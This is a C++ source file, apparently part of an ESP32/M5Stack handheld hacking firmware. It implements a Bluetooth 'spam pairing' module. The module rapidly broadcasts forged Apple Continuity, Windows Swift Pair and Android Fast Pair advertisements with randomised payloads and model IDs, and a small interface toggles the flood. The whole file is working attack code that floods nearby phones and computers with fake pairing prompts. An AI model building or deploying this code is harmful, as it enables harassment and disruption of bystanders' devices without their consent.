#include "modules/ble/BleSpam.h"

#include <BLEAdvertising.h>
#include <BLEDevice.h>
#include <WiFi.h>

#include "boruta_config.h"
#include "core/ModuleManager.h"
#include "modules/ble/BleCore.h"
#include "ui/Theme.h"
#include "ui/Ui.h"

// Spam pairing na wysokim API BLEAdvertising (bez surowego esp_ble_gap -> bez
// problemów ze ścieżkami IDF). Różnorodność pakietów daje losowanie payloadu;
// losowego MAC per pakiet tu nie ustawiamy (ograniczenie tego API).
namespace boruta {

namespace {

// Arduino String z surowych bajtów, z zachowaniem bajtów 0x00 (concat char po char).
String mkStr(const uint8_t* p, int n) {
  String s; s.reserve(n);
  for (int i = 0; i < n; ++i) s.concat((char)p[i]);
  return s;
}

// Apple Continuity — manufacturer data (zaczyna się od company id 0x4C 0x00).
String applePayload() {
  static const uint8_t actions[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2d, 0x2f, 0x01, 0x06, 0x20, 0xc0};
  uint8_t b[25]; int i = 0;
  b[i++] = 0x4C; b[i++] = 0x00; b[i++] = 0x07; b[i++] = 0x19; b[i++] = 0x07;
  b[i++] = actions[esp_random() % sizeof(actions)];
  for (int j = 0; j < 3; ++j) b[i++] = esp_random() & 0xFF;
  for (int j = 0; j < 16; ++j) b[i++] = esp_random() & 0xFF;
  return mkStr(b, i);
}

// Windows Swift Pair — Microsoft manufacturer data (0x06 0x00).
String windowsPayload() {
  uint8_t b[16]; int i = 0;
  b[i++] = 0x06; b[i++] = 0x00; b[i++] = 0x03; b[i++] = 0x00; b[i++] = 0x80;
  int n = 3 + (esp_random() % 6);
  for (int j = 0; j < n; ++j) b[i++] = 'A' + (esp_random() % 26);
  return mkStr(b, i);
}

// Android Fast Pair — service data pod UUID 0xFE2C (3-bajtowy model id).
String androidModel() {
  static const uint32_t models[] = {0xCD8256, 0x0000F0, 0x821F66, 0x92BBBD, 0x9601F5};
  uint32_t m = models[esp_random() % (sizeof(models)/sizeof(models[0]))];
  uint8_t b[3] = {(uint8_t)((m >> 16) & 0xFF), (uint8_t)((m >> 8) & 0xFF), (uint8_t)(m & 0xFF)};
  return mkStr(b, 3);
}

}  // namespace

void BleSpam::onEnter() {
  WiFi.mode(WIFI_OFF);
  bleEnsureInit();
  bleStopAll();                 // wyczyść reklamę/skan z poprzedniego modułu
  running_ = true; lastAdv_ = 0;
  if (mgr_) mgr_->invalidate();
}

void BleSpam::onExit() {
  running_ = false;
  bleStopAll();                 // zatrzymaj nasz advertising (bez deinit)
}

void BleSpam::advertiseOnce() {
  Mode m = mode_;
  if (m == Mode::All) m = (Mode)(esp_random() % 3);

  BLEAdvertising* adv = BLEDevice::getAdvertising();
  adv->stop();
  BLEAdvertisementData data;
  if (m == Mode::Android) {
    data.setServiceData(BLEUUID((uint16_t)0xFE2C), androidModel());
  } else {
    data.setManufacturerData(m == Mode::Windows ? windowsPayload() : applePayload());
  }
  adv->setAdvertisementData(data);
  adv->start();
  ++sent_;
}

void BleSpam::tick(uint32_t now) {
  if (running_ && now - lastAdv_ > 40) { lastAdv_ = now; advertiseOnce(); }
  if (now - lastDraw_ > 500) { lastDraw_ = now; if (mgr_) mgr_->invalidate(); }
}

void BleSpam::handleKey(const InputEvent& ev) {
  switch (ev.key) {
    case Key::Back: if (mgr_) mgr_->pop(); return;
    case Key::Left:  mode_ = (Mode)(((int)mode_ + 3) % 4); break;
    case Key::Right: mode_ = (Mode)(((int)mode_ + 1) % 4); break;
    case Key::Select: running_ = !running_; if (!running_) BLEDevice::getAdvertising()->stop(); break;
    default: break;
  }
  if (mgr_) mgr_->invalidate();
}

void BleSpam::draw(M5GFX& g) {
  auto& hal = Hal::instance();
  ui::drawStatusBar(g, "BLE / Spam Pairing", hal.sdReady(), hal.batteryLevel(), hal.isCharging());
  const int top = theme::STATUS_H + 2;
  g.setTextSize(1); g.setTextDatum(top_left);   // anty-migotanie: bez pełnego fillRect
  int y = top;
  const char* mn = mode_ == Mode::Apple ? "Apple" : mode_ == Mode::Android ? "Android"
                 : mode_ == Mode::Windows ? "Windows" : "All (losowo)";
  ui::drawStatusWord(g, y, running_ ? "NADAJE" : "stop",
                     running_ ? theme::DANGER : theme::DIM); y += 16;
  ui::drawField(g, y, "Tryb", mn, theme::ACCENT, 86); y += 12;
  ui::drawField(g, y, "Pakiety", String((int)sent_), theme::FG, 86); y += 14;
  g.setTextColor(theme::WARN, theme::BG);

  ui::drawKeyHints2(g, "[,/.]Tryb|[OK]Start/Stop", "[`]Wstecz");
}

}  // namespace boruta
